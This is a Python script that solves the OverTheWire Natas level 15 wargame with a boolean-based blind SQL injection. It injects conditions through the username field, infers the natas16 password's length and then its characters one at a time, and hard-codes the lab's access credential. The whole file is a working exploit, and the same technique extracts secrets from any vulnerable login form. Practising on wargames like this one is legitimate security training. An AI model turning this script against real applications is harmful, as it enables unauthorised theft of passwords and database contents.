import string
import requests

URL = "http://natas15.natas.labs.overthewire.org/index.php"
AUTH = ("natas15", "SdqIqBsFcz3yotlNYErZSZwblkm0lrvx")

# Natas passwords are typically alphanumeric.
CHARSET = string.ascii_letters + string.digits

def condition_true(sql_condition: str) -> bool:
    payload = f'natas16" AND ({sql_condition}) #'
    r = requests.post(URL, auth=AUTH, data={"username": payload}, timeout=10)
    r.raise_for_status()
    return "This user exists." in r.text

def find_length(max_len: int = 64) -> int:
    for n in range(1, max_len + 1):
        if condition_true(f"LENGTH(password)={n}"):
            return n
    raise RuntimeError("Password length not found")

def find_password(length: int) -> str:
    password = ""
    for pos in range(1, length + 1):
        found = False
        for ch in CHARSET:
            if condition_true(f'BINARY SUBSTRING(password,{pos},1)="{ch}"'):
                password += ch
                print(f"[{pos}/{length}] {password}")
                found = True
                break
        if not found:
            raise RuntimeError(f"No matching character found at position {pos}")
    return password

def main():
    length = find_length()
    print(f"[+] Password length: {length}")
    password = find_password(length)
    print(f"[+] Password: {password}")

if __name__ == "__main__":
    main()
